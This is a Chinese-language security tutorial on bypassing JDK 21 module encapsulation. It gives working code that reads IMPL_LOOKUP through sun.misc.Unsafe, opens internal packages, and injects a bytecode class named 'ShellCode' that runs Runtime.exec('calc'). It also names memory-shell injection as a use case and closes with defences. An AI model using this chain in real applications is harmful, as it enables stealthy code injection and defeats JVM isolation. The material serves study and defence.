---
title: "JDK21强封装突破"
slug: dq7sz6k07hbnai0z
doc_id: 271915821
category: "运行时安全"
path: "运行时安全 / 反射 / 反射绕过 / Unsafe"
created: 2026-05-30 08:21
updated: 2026-06-09 13:21
words: 15927
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/dq7sz6k07hbnai0z
---
# 前言
任何试图通过 `Field.setAccessible(true)` 或 `Method.setAccessible(true)` 访问 `java.base` 模块内部类的代码，运行时立刻抛出 `InaccessibleObjectException`。

我们了解过在JDK17中反射限制的突破，是利用Unsafe API来突破限制，本文我们将详细学习在JDK21中从Unsafe到IMPL_LOOKUP的权限提升利用链原理，和jdk17是一样的



```plain
import java.lang.reflect.Field;

public class Test {
    public static void main(String[] args) throws Exception{
        Field field = Class.forName("java.lang.invoke.MethodHandles$Lookup").getDeclaredField("IMPL_LOOKUP");
        field.setAccessible(true);
    }
}
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780391270882-137735fb-9dde-47d9-bcfc-73526d0ff434.png)

检查逻辑在java.lang.reflect.AccessibleObject#checkCanSetAccessible(java.lang.Class<?>, java.lang.Class<?>, boolean)这个方法中

```plain
    private boolean checkCanSetAccessible(Class<?> caller,
                                          Class<?> declaringClass,
                                          boolean throwExceptionIfDenied) {
        if (caller == MethodHandle.class) {
            throw new IllegalCallerException();   // should not happen
        }

        if (caller == null) {
            // No caller frame when a native thread attaches to the VM
            // only allow access to a public accessible member
            boolean canAccess = Reflection.verifyPublicMemberAccess(declaringClass, declaringClass.getModifiers());
            if (!canAccess && throwExceptionIfDenied) {
                throwInaccessibleObjectException(caller, declaringClass);
            }
            return canAccess;
        }

        Module callerModule = caller.getModule();
        Module declaringModule = declaringClass.getModule();

        if (callerModule == declaringModule) return true;
        if (callerModule == Object.class.getModule()) return true;
        if (!declaringModule.isNamed()) return true;

        String pn = declaringClass.getPackageName();
        int modifiers = ((Member)this).getModifiers();

        // class is public and package is exported to caller
        boolean isClassPublic = Modifier.isPublic(declaringClass.getModifiers());
        if (isClassPublic && declaringModule.isExported(pn, callerModule)) {
            // member is public
            if (Modifier.isPublic(modifiers)) {
                return true;
            }

            // member is protected-static
            if (Modifier.isProtected(modifiers)
                && Modifier.isStatic(modifiers)
                && isSubclassOf(caller, declaringClass)) {
                return true;
            }
        }

        // package is open to caller
        if (declaringModule.isOpen(pn, callerModule)) {
            return true;
        }

        if (throwExceptionIfDenied) {
            throwInaccessibleObjectException(caller, declaringClass);
        }
        return false;
    }
```

方法检查目标成员所在包是否对调用者模块 `open`。`java.base` 模块的 `java.lang.invoke` 包既没有 export 给未命名模块的深度反射权限，更没有 `opens`，这条路被堵死。

但 JDK 自身内部仍然需要跨模块的深度访问能力。这个能力被封装在一个特殊对象里——`MethodHandles.Lookup` 类的静态字段 `IMPL_LOOKUP`。拿到它，等价于拿到 JVM 内部的万能钥匙。



# 环境验证
**验证模块系统可用**

```plain
java --list-modules
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780392195266-f2a08953-0d1d-45c0-b4f8-7ee56fc3fb6d.png)

**验证模块封装生效**

```plain
public class Test {
    public static void main(String[] args) throws Exception{
        Field field = Class.forName("java.lang.invoke.MethodHandles$Lookup").getDeclaredField("IMPL_LOOKUP");
        System.out.println("对象获取成功：" + field);
        System.out.println("对象类型：" + field.getType());
        System.out.println("对象修饰符：" + field.getModifiers());
        field.setAccessible(true);
    }
}
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780392326684-dfaa5128-67a6-4ec1-a281-c1bb9027b51d.png)`Field 修饰符: 24`。24 = `0x18` = `Modifier.STATIC (0x08) | Modifier.FINAL (0x10)`，说明 `IMPL_LOOKUP` 是一个 `static final` 字段。这是一个包级私有（package-private）的静态常量——它没有 `public`/`private`/`protected` 修饰符（第 0~2 位均为 0）。说明IMPL_LOOKUP字段只能在java.lang.invoke包内部使用



# 模块系统访问控制分析
在了解如何绕过前，我们必须要知道具体的检查逻辑

主要看java.lang.reflect.AccessibleObject#checkCanSetAccessible(java.lang.Class<?>, java.lang.Class<?>, boolean)这个方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780393476304-168707cf-612d-451d-bca5-f471922a40f0.png)

未命名模块就是所有不在model-path（模块路径），而在classpath（类路径）上加载的代码

为了保证兼容性，未命名模块拥有非常宽松的权限：

+ **全开放：** 未命名模块可以访问所有其他模块（包括系统自带的 java.base 等）**导出（exports）**出来的所有公共类。
+ **全导出：** 未命名模块中定义的所有包，对所有其他模块都是可见的（尽管命名模块不能直接依赖它，见下文）。
+ **名字为空：** 如果你在代码里调用 class.getModule().getName()，对于未命名模块，它会返回 null。



**核心判断在 **`**declaringModule.isOpen(pn, callerModule)**`**。**`java.base` 模块的 `module-info.java` 里，`java.lang.invoke` 包只有 `exports`（允许其他模块在**编译时**和**运行时**访问这个包里的 public 类和成员），没有 `opens`（允许其他模块在**运行时**对这个包进行**深度反射访问**）。因此该检查必定返回 `false`。![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780395301638-f5c0f769-1208-4363-90e1-2998cdd34223.png)



# MethodHandler.Lookup的信任体系
`MethodHandles.Lookup` 是 JDK 方法句柄机制的访问控制核心。每个 Lookup 实例携带两个关键属性：lookupClass（视角类）和 allowedModes（访问模式位掩码）。JVM 根据这两个属性决定该 Lookup 能访问哪些成员。

## 方法句柄
方法句柄就像c中的函数指针，它是**一种轻量级、强类型、可直接执行的的方法引用**。



方法句柄是为了解决反射的一些缺点而产生：

+ **性能：** 反射在每次调用时都要检查权限、进行参数的装箱/拆箱、类型检查，开销较大。方法句柄在创建（Lookup）时进行检查，一旦生成，JVM 的 JIT 编译器可以像对待普通字节码一样对其进行**内联优化**，速度接近直接调用。
+ **权限模型：** 反射是在运行时每次调用 invoke 都查一遍权限。方法句柄的权限检查发生在**获取句柄（Lookup）**的时候。如果你能拿到一个句柄，说明你已经通过了权限检查。
+ **灵活性：** 它不只是为了调用方法，还可以进行“函数式”的变换（比如绑定参数、改变参数顺序、适配类型等）。



**方法句柄与模块系统之间的关系：**

+ **强封装：** 在 Java 9+ 的模块系统中，即使你拿到了 MethodHandles.Lookup 对象，如果你尝试去查找一个没有对你 opens（开启）或 exports（导出）的包里的方法，查找过程会**直接失败**（抛出 IllegalAccessException）。
+ **权限转移：** 方法句柄有一个强大的特性——**权限转移**。
+ 如果 A 模块（拥有私有权限）获取了一个私有方法的 MethodHandle。
+ A 模块可以把这个 MethodHandle 传给 B 模块。
+ B 模块即使没有访问 A 模块私有成员的权限，也可以直接执行这个句柄。
+ 这就好比 A 把自己家的**钥匙**（句柄）直接给了 B，而不需要 B 去翻墙（反射）。



## 访问模式位定义
定义在java.lang.invoke.MethodHandles.Lookup中

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780396523970-475bd784-e2e5-45d0-bf41-002668b1f717.png)

| 常量 | 十六进制 | 二进制 | 含义 |
| :---: | :---: | :---: | :---: |
| PUBLIC | 0x01 | 0000001 | 只能访问公共成员 |
| PRIVATE | 0x02 | 0000010 | 可以访问私有成员（要求必须在同一个类中） |
| PROTECTED | 0x04 | 0000100 | 可以访问受保护成员 |
| PACKAGE | 0x08 | 0001000 | 可以访问同包下的成员 |
| MODULE | 0x10 | 0010000 | 可以访问整个模块内导出的成员 |
| UNCONDITIONAL | 0x20 | 0100000 | 无条件公有访问 |
| ORIGINAL | 0x40 | 1000000 | 表示这个 Lookup 是否是从初始类创建的，没有经过转换 |
| TRUSTED | 0xFFFFFFFF | 全部置1 | 完全可信 |


`TRUSTED = -1` 在补码表示下即 `0xFFFFFFFF`，所有模式位全部置 1。持有 TRUSTED 模式的 Lookup 可以访问任意模块、任意包、任意访问级别的成员。



## IMPL_LOOKUP
### 定义
![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780396662617-8db74b57-7581-4288-8ae1-d814804ed464.png)

三个参数：

+  `lookupClass = Object.class`（位于 `java.lang` 包，`java.base` 模块）； 
+  `previousLookupClass = null`； 
+  `allowedModes = TRUSTED`。（自身权限） 

 

它以 `java.base` 模块的视角持有完全信任的访问权限。我们可以在代码中通过 `MethodHandles.Lookup.class.getDeclaredField("IMPL_LOOKUP")` 获取其 Field 元数据。



### 权限检查流程
当调用 `Lookup.findVirtual()`、`findStatic()`、`findGetter()` 等方法时，内部执行 `Lookup.checkAccess()`：

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780397155419-ce431de5-77a7-4fde-8213-26bb4cb974d7.png)

可以看到当allowedModes位TRUSTED的时候所有访问检测就会短路。拿到这个对象，就拿到了 JVM 内部的超级权限。![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780397329251-5a421e6c-1f57-47a7-964c-11209286433f.png)



### 普通lookup的访问限制
MethodHandler提供了一系列方法可以获取当前类的lookup信息

```plain
package moon5.fun;

import java.lang.invoke.MethodHandles;
import java.lang.invoke.MethodType;

public class TestLookupModes {
    public static void main(String[] args) throws Exception {

        //获取当前类的Lookup以及该Lookup的信息
        MethodHandles.Lookup myLookup = MethodHandles.lookup();
        System.out.println("当前Lookup是：" + myLookup);
        System.out.println("lookupClass：" + myLookup.lookupClass());
        System.out.println("lookupModes：0x" + Integer.toHexString(myLookup.lookupModes()));

        // 尝试用普通 Lookup 访问内部 API
        try {
            Class<?> internalUnsafe = Class.forName("jdk.internal.misc.Unsafe");
            myLookup.findStatic(internalUnsafe, "getUnsafe",
                    MethodType.methodType(internalUnsafe));
            System.out.println("[+] 访问成功（不应到达此处）");
        } catch (IllegalAccessException e) {
            System.out.println("[-] 普通 Lookup 无法访问内部 API:");
            System.out.println("    " + e.getMessage());
        }

        // publicLookup 的权限更低
        MethodHandles.Lookup pubLookup = MethodHandles.publicLookup();
        System.out.println();
        System.out.println("publicLookup: " + pubLookup);
        System.out.println("lookupModes: 0x" +
                Integer.toHexString(pubLookup.lookupModes()));
    }
}

```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780402831352-1766fc43-600d-471f-844c-bebbcf4ae750.png)

 在 JDK 21 环境下，普通 Lookup（0x5f） 哪怕在本地模块内权限全满，也因为缺失 `0x20` 权限而无法染指核心内部 API；而 publicLookup（0x20） 步子迈得大却毫无深层访问权。  

 

# 利用链分析
![](https://cdn.nlark.com/yuque/0/2026/svg/40517814/1779611401845-7a2a93c5-a642-411f-bbf2-6b1794ec45aa.svg)

整条利用链的入口是 `sun.misc.Unsafe`。sun.misc包是在jdk.unsupported 模块中的，我们来看一下这个模块的定义

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780403784904-c52a6ea3-b24f-4b77-af9d-29cfd7a48097.png)`opens sun.misc` 意味着任何模块（包括未命名模块，即 classpath 代码）都可以对 `sun.misc` 包内的类执行 `setAccessible(true)`。JDK 保留这个口子的原因是大量生态框架（Netty、Gson、Kryo 等）依赖 `sun.misc.Unsafe`，贸然关闭会引发大面积兼容性灾难。

## 获取Unsafe实例
我们可以通过theUnsafe字段来获取Unsafe的单例实例

```plain
private static final Unsafe theUnsafe = new Unsafe();
```

```plain
package moon5.fun;

import sun.misc.Unsafe;

import java.lang.reflect.Field;

public class GetUnsafe {
    public static void main(String[] args) throws Exception{
        Field theUnsafe = Unsafe.class.getDeclaredField("theUnsafe");
        theUnsafe.setAccessible(true);
        Unsafe unsafe = (Unsafe) theUnsafe.get(null);
        System.out.println(unsafe.getClass().getName());
    }
}
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780404246994-2c2fb474-95ea-474e-a508-62e644b0199a.png)



## 从Unsafe到IMPL_LOOKUP
`Unsafe.getObject()` 直接从对象的内存布局中读取字段值，完全绕过 `java.lang.reflect` 的访问检查和模块系统的 opens 验证。



### 原理拆解
> JVM 中的静态字段存储在类的元数据区域（Class 结构的 mirror 对象上）。`Unsafe.staticFieldOffset(Field)` 返回该字段在对应 Class 对象上的内存偏移量，`Unsafe.getObject(Class, offset)` 直接从该偏移量读取引用值。这两个操作发生在 JVM native 层，不经过任何 Java 层面的访问控制。
>

HotSpot 中 `Unsafe.getObject` 的 native 实现：

```plain
// src/hotspot/share/prims/unsafe.cpp
 UNSAFE_ENTRY(jobject, Unsafe_GetObject(JNIEnv* env, jobject unsafe,
                                        jobject obj, jlong offset)) {
   oop p = JNIHandles::resolve(obj);
   assert_field_offset_sane(p, offset);
   oop v = HeapAccess<>::oop_load_at(p, offset);  // 直接内存读取
   return JNIHandles::make_local(THREAD, v);
 } UNSAFE_END
```

`HeapAccess::oop_load_at` 是裸内存读取，不涉及任何 Java 访问控制逻辑。这是绕过的根本原因——**模块系统的检查运作在 Java 反射框架层面，而 Unsafe 在 JVM native 层面操作内存，两者不在同一个抽象层级。**

****

**getDeclaredField**只是去访问字段的元数据，不会触发去检查边界（只要没有SecurityManager，不过JDK21已经移除了），但是不能通过Field.get()，会触发checkCanSetAccessible，不过Unsafe是直接从内存读取的，不需要Filed.get()



### 代码实现
```plain
package moon5.fun;

import sun.misc.Unsafe;

import java.lang.invoke.MethodHandles;
import java.lang.invoke.MethodType;
import java.lang.reflect.Field;

public class TestLookupModes {
    public static MethodHandles.Lookup getImplLookup() throws Exception {
        // Step 1: 获取 Unsafe 实例
        Field theUnsafeField = Unsafe.class.getDeclaredField("theUnsafe");
        theUnsafeField.setAccessible(true);
        Unsafe unsafe = (Unsafe) theUnsafeField.get(null);

        // Step 2: 获取 IMPL_LOOKUP 字段的 Field 对象
        Field implLookupField = MethodHandles.Lookup.class
                .getDeclaredField("IMPL_LOOKUP");

        // Step 3: 通过 Unsafe 获取静态字段偏移量
        long offset = unsafe.staticFieldOffset(implLookupField);

        // Step 4: 直接从内存读取 IMPL_LOOKUP 的值
        MethodHandles.Lookup implLookup = (MethodHandles.Lookup)
                unsafe.getObject(MethodHandles.Lookup.class, offset);

        return implLookup;
    }

    public static void main(String[] args) throws Exception {
        MethodHandles.Lookup implLookup = getImplLookup();
        System.out.println("[+] IMPL_LOOKUP: " + implLookup);
        System.out.println("[+] lookupModes: 0x" +
                Integer.toHexString(implLookup.lookupModes()));
    }
}

```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780405550786-71efb8aa-8598-4f82-b6ea-5da97a762ad4.png)

`lookupModes()` 方法内部会将 `allowedModes` 与 `ALL_MODES(0x7F)` 做 AND 运算再返回，因此 TRUSTED 模式的 `-1 & 0x7F = 0x7F`。

## 利用IMPL_LOOKUP突破模块边界
拿到IMPL_LOOKUP之后我们需要考虑之后可以干什么



### 动态打开任意模块包
`java.lang.Module` 类有一个非公有方法 `implAddOpens(String pn, Module other)`，可以在运行时将指定包对目标模块开放深度反射。正常代码无法调用它，但 IMPL_LOOKUP 不受此限制。![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780405771954-d4beba6f-739c-463b-ab93-71c1237b5bd9.png)

```plain
package moon5.fun;

import java.lang.invoke.MethodHandle;
import java.lang.invoke.MethodHandles;
import java.lang.invoke.MethodType;

public class ModuleBreaker {
    public static void main(String[] args) throws Throwable {
        //直接调用之前的方法获取IMPL_LOOKUP
        MethodHandles.Lookup implLookup = TestLookupModes.getImplLookup();

        //先验证jdk.internal.misc不可反射
        Module javaBase = Object.class.getModule();
        Module myModule = ModuleBreaker.class.getModule();
        System.out.println("[*] 打开前 jdk.internal.misc opened: " +
                javaBase.isOpen("jdk.internal.misc", myModule));

        // 调用 Module.implAddOpens
        MethodHandle implAddOpens = implLookup.findVirtual(
                Module.class,
                "implAddOpens",
                MethodType.methodType(void.class, String.class, Module.class)
        );
        implAddOpens.invoke(javaBase, "jdk.internal.misc", myModule);

        // 打开后验证
        System.out.println("[+] 打开后 jdk.internal.misc opened: " +
                javaBase.isOpen("jdk.internal.misc", myModule));

        // 现在可以用传统反射访问 jdk.internal.misc.Unsafe
        Class<?> internalUnsafe = Class.forName("jdk.internal.misc.Unsafe");
        java.lang.reflect.Method getUnsafe =
                internalUnsafe.getDeclaredMethod("getUnsafe");
        getUnsafe.setAccessible(true);  // 不再抛异常
        Object theInternalUnsafe = getUnsafe.invoke(null);
        System.out.println("[+] jdk.internal.misc.Unsafe: " + theInternalUnsafe);

    }
}

```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780406512394-d7839968-93c0-4e3f-adfb-a901ed3ac5a4.png)



### 直接通过IMPL_LOOKUP访问内存API
IMPL_LOOKUP 本身就拥有完全信任权限，可以直接通过 `findStatic` / `findVirtual` 获取任意内部方法的 MethodHandle，不需要先打开模块，场景一的价值在于"打开后可以用传统反射"，适合需要批量操作的情况。场景二更轻量，适合精确调用某个特定方法。

```plain
MethodHandles.Lookup implLookup = TestLookupModes.getImplLookup();
        Class<?> internalUnsafeClass = Class.forName("jdk.internal.misc.Unsafe");
        MethodHandle getUnsafe = implLookup.findStatic(
                internalUnsafeClass,
                "getUnsafe",
                MethodType.methodType(internalUnsafeClass)
        );
        System.out.println(getUnsafe.invoke());
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780451605337-c86de540-89b6-4f0f-9b1f-0743085ad121.png)



### 运行时字节码注入
通过 IMPL_LOOKUP 调用 `MethodHandles.Lookup.defineClass(byte[])`，可以在任意包内定义新类

在 `java.base` 模块的包内定义类需要字节码的包名与 lookupClass 一致。`defineClass` 内部会检查 `classBytes` 中定义的类的包名是否与 Lookup 的 `lookupClass` 所在包匹配。字节码生成可用 ASM 库或手工构造。

```plain
 MethodHandles.Lookup implLookup = TestLookupModes.getImplLookup();
        // 构造一个以 java.lang.Thread 为 lookupClass 的 Lookup
        MethodHandle privateLookupCtor = implLookup.findConstructor(
                MethodHandles.Lookup.class,
                MethodType.methodType(void.class,
                        Class.class, Class.class, int.class)
        );
        MethodHandles.Lookup threadLookup = (MethodHandles.Lookup)
                privateLookupCtor.invoke(Thread.class, null, -1);

        byte[] classBytes = getClassBytes();
        Class<?> injected = threadLookup.defineClass(classBytes);
        System.out.println(injected.getName());
        injected.getDeclaredConstructor().newInstance();
```

可以通过ASMplugin插件来生成

```plain
private static byte[] getClassBytes() {
        ClassWriter classWriter = new ClassWriter(0);
        FieldVisitor fieldVisitor;
        RecordComponentVisitor recordComponentVisitor;
        MethodVisitor methodVisitor;
        AnnotationVisitor annotationVisitor0;

        classWriter.visit(V21, ACC_PUBLIC | ACC_SUPER, "java/lang/ShellCode", null, "java/lang/Object", null);

        classWriter.visitSource("ShellCode.java", null);

        {
            methodVisitor = classWriter.visitMethod(ACC_PUBLIC, "<init>", "()V", null, null);
            methodVisitor.visitCode();
            Label label0 = new Label();
            methodVisitor.visitLabel(label0);
            methodVisitor.visitLineNumber(5, label0);
            methodVisitor.visitVarInsn(ALOAD, 0);
            methodVisitor.visitMethodInsn(INVOKESPECIAL, "java/lang/Object", "<init>", "()V");
            methodVisitor.visitInsn(RETURN);
            Label label1 = new Label();
            methodVisitor.visitLabel(label1);
            methodVisitor.visitLocalVariable("this", "Lmoon5/fun/ShellCode;", null, label0, label1, 0);
            methodVisitor.visitMaxs(1, 1);
            methodVisitor.visitEnd();
        }
        {
            methodVisitor = classWriter.visitMethod(ACC_STATIC, "<clinit>", "()V", null, null);
            methodVisitor.visitCode();
            Label label0 = new Label();
            Label label1 = new Label();
            Label label2 = new Label();
            methodVisitor.visitTryCatchBlock(label0, label1, label2, "java/io/IOException");
            methodVisitor.visitLabel(label0);
            methodVisitor.visitLineNumber(8, label0);
            methodVisitor.visitMethodInsn(INVOKESTATIC, "java/lang/Runtime", "getRuntime", "()Ljava/lang/Runtime;");
            methodVisitor.visitLdcInsn("calc");
            methodVisitor.visitMethodInsn(INVOKEVIRTUAL, "java/lang/Runtime", "exec", "(Ljava/lang/String;)Ljava/lang/Process;");
            methodVisitor.visitInsn(POP);
            methodVisitor.visitLabel(label1);
            methodVisitor.visitLineNumber(11, label1);
            Label label3 = new Label();
            methodVisitor.visitJumpInsn(GOTO, label3);
            methodVisitor.visitLabel(label2);
            methodVisitor.visitLineNumber(9, label2);
            methodVisitor.visitFrame(Opcodes.F_SAME1, 0, null, 1, new Object[]{"java/io/IOException"});
            methodVisitor.visitVarInsn(ASTORE, 0);
            Label label4 = new Label();
            methodVisitor.visitLabel(label4);
            methodVisitor.visitLineNumber(10, label4);
            methodVisitor.visitTypeInsn(NEW, "java/lang/RuntimeException");
            methodVisitor.visitInsn(DUP);
            methodVisitor.visitVarInsn(ALOAD, 0);
            methodVisitor.visitMethodInsn(INVOKESPECIAL, "java/lang/RuntimeException", "<init>", "(Ljava/lang/Throwable;)V");
            methodVisitor.visitInsn(ATHROW);
            methodVisitor.visitLabel(label3);
            methodVisitor.visitLineNumber(12, label3);
            methodVisitor.visitFrame(Opcodes.F_SAME, 0, null, 0, null);
            methodVisitor.visitInsn(RETURN);
            methodVisitor.visitLocalVariable("e", "Ljava/io/IOException;", null, label4, label3, 0);
            methodVisitor.visitMaxs(3, 1);
            methodVisitor.visitEnd();
        }
        classWriter.visitEnd();

        return classWriter.toByteArray();
    }
```

### 对比
| 场景 | 操作方式 | 效果范围 | 适用情况 |
| :---: | :---: | :---: | :---: |
| 打开模块包 | Module.implAddOpens | 当前 JVM 生命周期内，所有反射调用可用 | 需要对目标包做大量反射操作 |
| 直接 MethodHandle | implLookup.findXxx | 单次方法调用 | 精确调用某个内部方法 |
| 字节码注入 | Lookup.defineClass | 在目标包内植入持久化类 | 内存马注入、Agent 逻辑植入 |




# 防御
## JVM层面
使用 `--limit-modules` 排除 `jdk.unsupported`

```plain
 java --limit-modules java.base,java.logging,java.sql -jar app.jar
```

如果应用不依赖 `sun.misc.Unsafe`（或可以替换为 `java.lang.invoke.VarHandle`），直接排除 `jdk.unsupported` 模块。此时 `Unsafe.class` 不可加载，利用链在第一步就断裂。



sun.misc.Unsafe在JDK24中已被废弃



## 应用层面
**RASP 检测**

监控以下行为组合作为告警指标：

+  对 `sun.misc.Unsafe.theUnsafe` 字段的反射访问 
+  `Unsafe.staticFieldOffset()` 的调用目标指向 `java.lang.invoke` 包内的字段 
+  `Module.implAddOpens()` 的 MethodHandle 调用 

**Java Agent 监控**

通过 Instrumentation API 对 `sun.misc.Unsafe.getObject()` 做字节码插桩，记录所有对 `MethodHandles.Lookup.class` 的内存读取操作。
